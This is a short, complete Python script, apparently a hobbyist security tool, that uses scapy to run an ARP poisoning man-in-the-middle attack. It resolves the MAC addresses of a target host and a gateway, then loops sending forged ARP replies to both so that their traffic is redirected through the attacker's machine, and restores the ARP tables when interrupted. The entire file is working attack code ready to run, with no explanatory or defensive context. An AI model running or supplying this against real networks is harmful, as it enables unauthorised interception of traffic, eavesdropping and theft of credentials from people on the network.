import subprocess
import scapy.all as scapy
import time
import optparse

def user_input():
    parse_object = optparse.OptionParser()
    parse_object.add_option("-t","--target",dest="target",help="Target IP")
    parse_object.add_option("-g","--getway",dest="getway",help="Getway IP")

    options = parse_object.parse_args()[0]
    if not options.target:
        print("please enter the Target IP")
    if not options.getway:
        print("please enter the Getway IP")
    return options

def get_mac_address(ipaddress):
    arp_request_package = scapy.ARP(pdst=ipaddress)
    broadcast_packet = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    combined_packet = broadcast_packet/arp_request_package
    answered_list = scapy.srp(combined_packet,timeout=1,verbose=False)[0]
    return answered_list[0][1].hwsrc

def arp_poisoning(ip1,ip2):
    target_mac = get_mac_address(ip1)
    arp_response = scapy.ARP(pdst=ip1,op=2,hwdst=target_mac,psrc=ip2)
    scapy.send(arp_response,verbose=False)

def reset_poisoning(ip1, gw):
    target_mac = get_mac_address(ip1)
    getway_mac = get_mac_address(gw)
    arp_response = scapy.ARP(pdst=ip1, op=2, hwdst=target_mac, psrc=gw,hwsrc=getway_mac)
    scapy.send(arp_response, verbose=False,count=6)

number = 0
ips = user_input()
target_ip = ips.target
getway_ip = ips.getway

try:
    while True:
        arp_poisoning(target_ip,getway_ip)
        arp_poisoning(getway_ip,target_ip)

        number  += 2

        print("\rsending packets...." + str(number),end="")

        time.sleep(3)
except KeyboardInterrupt:
    print("\n Quit & reset")
    reset_poisoning(target_ip, getway_ip)
    reset_poisoning(getway_ip, target_ip)